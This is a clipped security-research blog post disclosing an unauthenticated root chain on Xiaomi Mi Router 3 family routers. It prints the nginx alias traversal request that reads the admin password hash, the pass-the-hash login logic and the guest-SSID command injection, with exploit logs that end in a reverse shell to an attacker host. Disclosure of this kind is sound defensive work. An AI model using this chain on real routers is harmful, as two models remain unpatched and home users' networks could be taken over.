---
title: "Pass the Hash: Unauthenticated Root on the Xiaomi Mi Router 3 Family"
source: https://www.vulncheck.com/blog/xiaomi-mi-router-3-pass-the-hash-unauth-root
source_host: www.vulncheck.com
clip_date: 2026-12-15T18:20:05+08:00
trace_id: 3509930e-a6de-40ad-bf7a-5968ed4aad14
content_hash: 4bfa7f345bd00a4b90ee13ade4dd1791357127a376496f73744aa2d432a21dfb
status: synced
tags: []
series: null
feed_source: VulnCheck·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43775244-d011-8161-9220-d6ff10dc23e0
ioc:
  cves:
    - CVE-2018-14010
    - CVE-2019-18371
    - CVE-2026-135497
  cwes:
    - CWE-22
    - CWE-287
    - CWE-640
  hashes:
    - 31f59a34974aa7cf13962da32b13abd69d20ea10838997690c340555e5055c25
    - 886e0161721c4fc380fc18912d6d7b91ec8f319b15bf864b180f983b5e3b9525
    - a2ffa5c9be07488bbb04a3a47d3c5f6a
    - c15d15bc488340e0c5da6fe855abdaa5b4ad64b22cb73bc5c8bd997a5c74eec1
    - d70bcb0ad181e8126bb87befd97652786196f4a7
    - e2c9cc54392a15878a59e3dd758ea0f81a0c8164b49d5aa5ba7b825c64861a25
  domains: []
  tools: []
  techniques: []
---

Today, VulnCheck is disclosing [CVE-2026-135497](https://console.vulncheck.com/cve/CVE-2026-135497), an unauthenticated administrator takeover of the Xiaomi Mi Router 3 family: the Mi Router 3 (R3), 3C (R3C), Pro (R3P) and HD (R3D). It is being disclosed under VulnCheck's [coordinated vulnerability disclosure policy](https://vulncheck.com/vulnerability-disclosure-policy). All four models have reached end of life, so Xiaomi does not assign IDs for them; the CVE was issued through the VulnCheck CNA ([advisory](https://www.vulncheck.com/advisories/xiaomi-mi-router-3-3c-pro-hd-path-traversal-via-api-third-party-download-extdisks)). The chain was found while reproducing the [CVE-2018-14010](https://console.vulncheck.com/cve/CVE-2018-14010) guest Wi-Fi command injection from the exact vendor firmware, and it was proven to `uid=0(root)` against a lab that boots the R3 2.21.167 firmware under QEMU.

The takeover is two flaws that share one firmware:

-   An unauthenticated file read. The firmware's nginx fork maps a download path to a directory with a trailing-slash mismatch, so one GET walks out of that directory and returns any root-owned file, including the account file that stores the administrator password hash.
-   The hash is the password. The web login compares what the client sends against `sha1(nonce + stored_hash)`, and the `nonce` is a value the client itself supplies. The hash disclosed by the first flaw is all it takes to compute a valid login token. No cracking, no password.

Chained, they hand an administrator session to a client with no credentials. With [CVE-2018-14010](https://console.vulncheck.com/cve/CVE-2018-14010) that session becomes command execution as root. Without it, it is still a full authentication bypass of the management interface, which is reachable from the LAN by default.

The first flaw is the same nginx misconfiguration already published for the Mi WiFi R3G as [CVE-2019-18371](https://console.vulncheck.com/cve/CVE-2019-18371). That record names only the R3G. [CVE-2026-135497](https://console.vulncheck.com/cve/CVE-2026-135497) affects the R3, R3C, R3P and R3D, which share the same alias, along with the pass-the-hash login that makes the read enough to log in.

## Why this box

Xiaomi's Mi Router 3 line is a large consumer fleet that is years past its last firmware, and these are the builds that stay plugged in behind a home or small-office LAN long after support ends. [CVE-2018-14010](https://console.vulncheck.com/cve/CVE-2018-14010) already describes a root command injection in this family, but its record assumes an administrator session: both of the calls it abuses need the attacker to already be logged in. That assumption is the whole value of a credential, and this chain removes it. The reason to look past the command injection was simple. If the interface can be driven to root once you are admin, the only question left is whether you can become admin without a password, and the firmware answers yes twice over.

This find is a side effect of how the Initial Access team works now. As our CTO Jacob Baines wrote in [AI Has Changed VulnCheck](https://vulncheck.com/blog/ai-has-changed-vulncheck), the team runs an AI pipeline that turns a CVE into a tested exploit and its detection artifacts, which frees the humans to spend their time on the harder targets. A lot of that time goes to IoT and router firmware, which is most of what I work on. The pipeline does not only reproduce the n-day it is handed. Reproducing an old bug against the real vendor image, not against a CVE description, is where new ones keep falling out. To rebuild [CVE-2018-14010](https://console.vulncheck.com/cve/CVE-2018-14010) we had to boot the R3 firmware and read its web stack, and the unauthenticated file read and the pass-the-hash login were right there next to it. [CVE-2026-135497](https://console.vulncheck.com/cve/CVE-2026-135497) is that, a 2018 command injection we were only trying to reproduce, turned into an unauthenticated root chain because the firmware itself was in front of us.

## Reading the firmware

None of this is black-box. The China development-channel images are published by the vendor, and the application layer is a stock OpenWrt / LuCI stack with Xiaomi's additions. The work was done against verified artifacts, with the hashes recorded for the disclosure:

-   Mi Router 3 (R3) 2.21.167, China development channel, built 2017-09-20: `miwifi_r3_firmware_59c48_2.21.167.bin`, SHA-256 `31f59a34974aa7cf13962da32b13abd69d20ea10838997690c340555e5055c25`.
-   Mi Router Pro (R3P) 2.13.65, SHA-256 `e2c9cc54392a15878a59e3dd758ea0f81a0c8164b49d5aa5ba7b825c64861a25`.
-   Mi Router HD (R3D) 2.25.52, SHA-256 `886e0161721c4fc380fc18912d6d7b91ec8f319b15bf864b180f983b5e3b9525`.
-   Mi Router 3 international 2.10.46: `miwifi_r3_firmware_fbb2f_2.10.46_INT.bin`, SHA-256 `c15d15bc488340e0c5da6fe855abdaa5b4ad64b22cb73bc5c8bd997a5c74eec1`.

The R3 2.21.167 image was rebuilt into a lab and booted under full-system QEMU (MIPS). The R3P and R3D images carry the same nginx block and the same login code; they were read statically, not run. The 3C ships under the hardware name R3L; its 2.14.46 image carries the same nginx block and was read statically, not run. Every HTTP request and every line of logic below comes from reading that recovered source and firing it against the running R3 lab, not from a physical router.

## One GET reads any root file (CWE-22)

`sysapihttpd` is the nginx fork the firmware runs for its API, and its own config, `/etc/sysapihttpd/sysapihttpd.conf`, starts it with `user root root;`. Lines 140 to 142 map a download location to a directory:

```nginx
# /etc/sysapihttpd/sysapihttpd.conf
location /api-third-party/download/extdisks {
    alias /extdisks/;
}
```

The location prefix has no trailing slash and the alias has one. This is the classic nginx alias traversal: because nginx substitutes the matched prefix for the alias string, a request whose path continues past `extdisks` with `..` has that `..` appended after `/extdisks/`, and the result resolves out of the directory. `/api-third-party/download/extdisks../` becomes `/extdisks/../`, which is the filesystem root, served by a worker running as root.

The administrator password hash lives in `/etc/config/account`, the UCI `password` option under the `admin` section. So one unauthenticated request returns it:

```md
GET /api-third-party/download/extdisks../etc/config/account HTTP/1.1
Host: target
```

The traversal also works percent-encoded (`extdisks%2e%2e/`, `extdisks..%2f`, and fully encoded), and any other root-readable file is reachable the same way. This is the identical primitive published for the R3G as [CVE-2019-18371](https://console.vulncheck.com/cve/CVE-2019-18371); [CVE-2026-135497](https://console.vulncheck.com/cve/CVE-2026-135497) is that it is also present, unchanged, on the R3, R3C, R3P and R3D.

## The hash is the password (CWE-287, CWE-640)

Reading the hash would be a secondary leak if the login still required the plaintext behind it. It does not. The LuCI login handler, `XQSecureUtil.checkUser` (around line 190), verifies the client by comparing the value the client sends against `sha1(nonce + stored_hash)`:

```lua
-- XQSecureUtil.checkUser (LuCI), simplified
-- stored_hash is exactly the value /etc/config/account holds and the file read returns
local expected = sha1(nonce .. stored_hash)
if client_password == expected then
    -- authenticated
```

`nonce` is not a server secret. It is a value the client puts in its own login request, in the form `<type>_<deviceId>_<time>_<random>`. A build constant, `PWDKEY = "a2ffa5c9be07488bbb04a3a47d3c5f6a"`, is mixed into the derivation of the stored hash itself (the plaintext path is `stored_hash = sha1(password + PWDKEY)`), but that key is the same on every unit, not a per-device secret, and the login never needs it again once the stored hash is known.

So an attacker who has the disclosed `stored_hash` picks any `nonce`, sends `sha1(nonce + stored_hash)` as the password with that same `nonce`, and logs in as `admin`. The hash doesn't have to be cracked back to the password; it already is the password for login. This is the pass-the-hash half of [CVE-2026-135497](https://console.vulncheck.com/cve/CVE-2026-135497), and it is what turns the file read from an information leak into an authentication bypass.

## CVE-2018-14010

An administrator session is the precondition [CVE-2018-14010](https://console.vulncheck.com/cve/CVE-2018-14010) was waiting on. The guest Wi-Fi rent handler `wifiShareRentSwitch`, at `/cgi-bin/luci/api/misns/wifi_share_rent_switch`, formats the stored guest SSID into a `matool` command line and runs it through `popen` as root:

```md
matool --method api_call --params /device/wifi_rent/enable_wechat_pay "{\"password\":\"%s\",\"ssid\":\"%s\",\"encryption\":\"none\"}"
```

The SSID is stored first through `/cgi-bin/luci/api/misns/wifi_share_switch`, which only refuses an SSID that contains a backtick. A `$(...)` command substitution saved as the SSID therefore survives the check and runs as root when the rent handler is requested. Both calls require an admin session, which the first two flaws provide for free. The CVE record gives R3 2.22.15, R3C 2.12.15, R3P 2.14.5 and R3D 2.26.4 as the fixed builds for the injection; the tested images predate those.

## Fixed on two models, still present on two

The command injection is fixed on later builds. The takeover primitive is fixed on two of the four models only. In the latest release-channel firmware of each model, the nginx configuration reads:

-   Mi Router 3 (R3): 2.26.41, fixed. The location now ends with a slash.
-   Mi Router Pro (R3P): 2.16.31, fixed the same way.
-   Mi Router HD (R3D): 2.28.19, alias present.
-   Mi Router 3C (R3L): 2.14.46, alias present.

On the R3D and the 3C the alias is unchanged, so the file read and the pass-the-hash login still apply there; those builds were read statically, not run. The other update channel Xiaomi publishes (R3 2.27.120, R3P 2.13.68, R3D 2.29.5) also still carries the alias. What the admin session then reaches depends on the build: the command injection path is the pre-2.22.x story, and R3 2.26.10 keeps the rent handler but tightens the SSID check to refuse `` ` ; | $ & { } \ ``. The R3D and the 3C have no known fixed build.

## End to end

The chain is packaged as a [go-exploit](https://github.com/vulncheck-oss/go-exploit) module for VulnCheck's Initial Access feed. By default it needs no credentials: it reads `/etc/config/account` through the alias traversal, logs in with the disclosed hash, plants the injection as the guest SSID with the guest network left off, requests the rent handler, writes the previous guest settings back and logs out. The run below uses the firmware's own `nc` for the callback, so nothing is dropped on the router, and lands a root shell against the R3 2.21.167 lab (`172.20.0.2` is the router, `172.20.0.1` the attacker):

```md
chocapikk@pwntoaster:~/feed/cve-2018-14010$ ./build/cve-2018-14010_linux-amd64 -e -rhost 172.20.0.2 -lhost 172.20.0.1 -lport 4444 -c2 SimpleShellServer
time=2026-11-30T13:51:29.231Z level=STATUS msg="Starting listener on 172.20.0.1:4444"
time=2026-11-30T13:51:29.231Z level=STATUS msg="Starting target" index=0 host=172.20.0.2 port=80 ssl=false "ssl auto"=false
time=2026-11-30T13:51:29.232Z level=STATUS msg="No -password given, reading the administrator password hash through the nginx alias traversal"
time=2026-11-30T13:51:29.250Z level=SUCCESS msg="Read the administrator password hash: d70bcb0ad181e8126bb87befd97652786196f4a7"
time=2026-11-30T13:51:29.624Z level=STATUS msg="Logged in as 'admin'"
time=2026-11-30T13:51:31.239Z level=STATUS msg="Planted the injection as the guest Wi-Fi SSID, the guest network stays off"
time=2026-11-30T13:51:31.851Z level=STATUS msg="The rent handler ran its command line"
time=2026-11-30T13:51:31.885Z level=SUCCESS msg="Caught new shell from 172.20.0.2:46470"
time=2026-11-30T13:51:31.886Z level=STATUS msg="Active shell from 172.20.0.2:46470"
/bin/sh: can't access tty; job control turned off

BusyBox v1.19.4 (2017-09-20 18:16:04 CST) built-in shell (ash)
Enter 'help' for a list of built-in commands.

/tmp # time=2026-11-30T13:51:32.185Z level=STATUS msg="Restored the guest Wi-Fi SSID, encryption, password and state; the web API cannot remove the 'mark' flag and the guest network sections the firmware creates on the first save"
time=2026-11-30T13:51:32.372Z level=STATUS msg="Logged out of the web interface"
time=2026-11-30T13:51:32.372Z level=STATUS msg="Waiting a maximum of 30 seconds for the payload"
time=2026-11-30T13:51:32.372Z level=SUCCESS msg="Exploit successfully completed" exploited=true
id
uid=0(root) gid=0(root)
/tmp # exit
```

The hash on the first `SUCCESS` line is read with no session, and the `admin` login a quarter second later uses only that hash. If an attacker does not want a full shell, the same path runs a single command and returns its output in the rent handler's reply:

```md
chocapikk@pwntoaster:~/feed/cve-2018-14010$ ./build/cve-2018-14010_linux-amd64 -e -rhost 172.20.0.2 -lhost 172.20.0.1 -lport 4444 -c2 SimpleShellServer -command 'id; uname -a'
time=2026-11-30T13:49:38.587Z level=STATUS msg="No -password given, reading the administrator password hash through the nginx alias traversal"
time=2026-11-30T13:49:38.594Z level=SUCCESS msg="Read the administrator password hash: d70bcb0ad181e8126bb87befd97652786196f4a7"
time=2026-11-30T13:49:39.040Z level=STATUS msg="Logged in as 'admin'"
time=2026-11-30T13:49:41.718Z level=STATUS msg="Planted the injection as the guest Wi-Fi SSID, the guest network stays off"
time=2026-11-30T13:49:42.608Z level=SUCCESS msg="The router ran the command and returned its output"
uid=0(root) gid=0(root)
Linux XiaoQiang 4.1.17+ #28 Sat Oct 31 17:56:39 KST 2020 mips GNU/Linux
time=2026-11-30T13:49:42.996Z level=STATUS msg="Restored the guest Wi-Fi SSID, encryption, password and state; the web API cannot remove the 'mark' flag and the guest network sections the firmware creates on the first save"
time=2026-11-30T13:49:43.213Z level=STATUS msg="Logged out of the web interface"
time=2026-11-30T13:49:43.213Z level=SUCCESS msg="Exploit successfully completed" exploited=true
```

## Timeline

-   2026-11-30: reported to VulnCheck disclosure.
-   2026-12-03: VulnCheck opened coordination with Xiaomi; Xiaomi declined to assign (all four models are end of life), confirming the models are listed on its [IoT support page](https://trust.mi.com/misrc/updates/iot?tab=support).
-   2026-12-08: [CVE-2026-135497](https://console.vulncheck.com/cve/CVE-2026-135497) allocated through the VulnCheck CNA.
-   2026-12-10: VulnCheck publishes this disclosure.
-   Vendor fix: R3 2.26.41 and R3P 2.16.31 correct the alias. None for the R3D and the 3C, whose latest firmware still has it.

## Takeaway

A trailing slash on an alias is a one-character bug, and on this firmware it reads the password store as root to anyone on the LAN. The login then treats the stored hash as the credential, so the leak is the whole authentication. Xiaomi corrected the alias on the R3 and the R3P, but the R3D and the 3C are out of support with it still in their latest firmware, still deployed, and still exposing a management interface that one request opens.

**Further reading:** For another Initial Access Intelligence firmware rebuild that ends at unauthenticated root, read [Code of the Day: Unauthenticated Root in Copeland XWEB EVO](https://vulncheck.com/blog/copeland-xweb-evo-unauthenticated-root).

## About VulnCheck

VulnCheck empowers organizations to transcend the challenges of vulnerability prioritization. Our suite of solutions provides product managers, PSIRT teams, and threat hunters with the tools required for accelerated, high-precision operations and infinite efficiency.

Recognizing the industry-wide necessity for superior data velocity and accuracy, we deliver high-fidelity insights to the market. We remain committed to surfacing critical intelligence on vulnerability exploitation and emerging trends, leveraging our unique dataset to support the practitioner community.

To deepen your understanding of these threats, [VulnCheck Exploit & Vulnerability Intelligence](https://vulncheck.com/product/exploit-intelligence) provides comprehensive coverage of global threat actors. Register for a demo to explore our intelligence today.
